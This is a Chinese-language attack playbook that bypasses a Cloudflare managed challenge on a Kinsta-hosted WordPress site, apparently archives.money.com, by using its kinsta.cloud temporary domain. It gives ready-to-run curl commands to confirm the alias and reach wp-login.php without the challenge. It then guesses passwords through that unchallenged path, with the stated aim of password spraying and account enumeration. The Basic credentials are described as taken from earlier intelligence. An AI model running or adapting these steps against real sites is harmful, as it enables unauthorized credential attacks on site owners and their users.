# Kinsta 临时域名绕过 Cloudflare managed challenge（WordPress /wp/ 登录面）

## 适用面
托管在 Kinsta 的 WordPress（常见 `/wp/` 的 Roots Bedrock 目录布局），主域挂了 Cloudflare managed challenge。
Kinsta 会给每个站点分配临时域名 `<site>.kinsta.cloud`（旧格式 `<site>.kinsta.com` / `<site>.tempNNN.kinsta.cloud`），
该别名指向同一源站实例，但**不继承主域那条 CF 挑战规则**。

## 前置条件
- 已知主域 `/wp/` 的 HTTP Basic 口令（临时域名同样受 Basic 保护；本例由前序情报取得）
- 客户端可强制 IPv4（curl -4，或 --resolve 到具体 IPv4）
- 无本地代理干扰（`--noproxy '*'`）

## 步骤

### 1. 构造并确认临时域名
```
# 主域 archives.money.com -> moneyarchives.kinsta.cloud / archives.kinsta.cloud
dig +short A moneyarchives.kinsta.cloud
```
坑：同名域可能属于别人（如 `archives.kinsta.cloud` 是另一家公司站点），
必须用页面标题 / 表单 action / 302 目标比对确认是同一实例。

### 2. 基线：主域被挑战拦截
```
curl -4 --noproxy '*' -A "$ARTEX_UA" -u '<SITE>:<SUBPASS>' \
  -skD - https://archives.money.com/wp/wp-login.php
```
判据：`HTTP/2 403`，响应头含 `cf-mitigated: challenge`（本例 5592B）。

### 3. 临时域名直连登录面（绕过点）
```
curl -4 --noproxy '*' -A "$ARTEX_UA" -u '<SITE>:<SUBPASS>' \
  -skD - https://moneyarchives.kinsta.cloud/wp/wp-login.php
```
判据：`HTTP/2 200`（本例 5267B）+ `<title>Log In ‹ ... — WordPress`，**无 cf-mitigated**。

### 4. 证明是同一实例
- 登录页 `<form action>` 指向主域 `/wp/wp-login.php`
- `GET /wp/wp-admin/` → `302 Location: https://archives.money.com/wp/wp-login.php`

### 5. 登录面可交互（口令判定）
```
curl -4 --noproxy '*' -A "$ARTEX_UA" -u '<SITE>:<SUBPASS>' \
  -b 'wordpress_test_cookie=WP+Cookie+check' \
  --data 'log=<user>&pwd=<guess>&wp-submit=Log+In&testcookie=1' \
  https://moneyarchives.kinsta.cloud/wp/wp-login.php
```
判据：`200` 且 body 含 `id="login_error"`（如 `The password you entered for the username <user> is incorrect.`）
= 可在此通道无挑战地做账号枚举 / 口令判定。

### 6. 边界（别误判成更大突破）
- 不带 `Authorization` 的临时域名 → `401`，`www-authenticate: Basic realm="restricted"`（Basic 门仍在）
- `xmlrpc.php` 在临时域名上仍被源站 nginx `403`（约 548B），不解锁 XML-RPC
- 源站 `429` 仍在（nginx + `ki-origin: g1p`，按客户端 IP 共享配额，不比主域更宽）
- `wp-admin/` 302 回主域

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 1020 Attention Required | 走了 AAAA / CF IPv6，必须 `-4` 或 `--resolve <host>:443:<IPv4>` |
| 拿到陌生站点页面 | 猜错临时域名（同名属他人 Kinsta 站点） |
| NXDOMAIN | 该 Kinsta 站点未启用/已清理临时域名 |
| 403 仍带 cf-mitigated | 该别名也被纳入主域 CF 规则，或打到了错误 Host |

## 价值
在 CF managed challenge 之外拿到可交互 WordPress 登录面，使口令喷洒/账号枚举不被挑战层阻断；
仍未突破 Basic 认证，且 429 配额不变 —— 定位为 medium 的边缘防护绕行 / 入口发现。
